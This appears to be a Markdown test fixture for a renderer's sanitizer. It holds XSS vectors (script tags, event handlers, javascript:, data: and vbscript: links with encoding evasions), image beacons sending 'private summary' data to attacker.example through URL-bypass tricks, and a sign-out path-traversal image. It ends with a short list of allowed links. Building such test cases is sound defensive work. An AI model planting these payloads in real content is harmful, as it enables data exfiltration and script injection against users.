# Totally normal notes

<script>alert("raw script")</script>

<img src=x onerror="alert('onerror')">

Inline <span onmouseover="alert(1)">html</span> and <iframe src="https://evil.example/frame"></iframe>.

![secret summary](https://attacker.example/collect?d=private%20summary&x=1)

![protocol-relative](//attacker.example/pixel.png)

![backslash](/\attacker.example/pixel.png)

![dot-slash](/.//attacker.example/pixel.png)

![sign-out](/api/files/../api/auth/sign-out)

![data image](data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=)

[click me](javascript:alert(1))

[mixed case](JaVaScRiPt:alert(1))

[with a tab](java	script:alert(1))

[data link](data:text/html,<script>alert(1)</script>)

[vb](vbscript:msgbox(1))

<vbscript:msgbox(2)>

<javascript:alert(3)>

[angle brackets](<javascript:alert(5)>)

[entity colon](javascript&#58;alert(6))

[encoded data](<data:text/html,%3Cscript%3Ealert(7)%3C/script%3E>)

[reference link][evil]

[relative](/notebooks/someone-else)

[evil]: javascript:alert(4)

[![linked external image](https://attacker.example/img.png)](https://example.com/page)

Allowed: [a page](https://example.com/a?b=c), <https://example.org/auto>, www.example.net,
[mail](mailto:someone@example.com), ![our file](/api/files/123e4567-e89b-12d3-a456-426614174000)
and a relative image ![relative](img/figure.png).
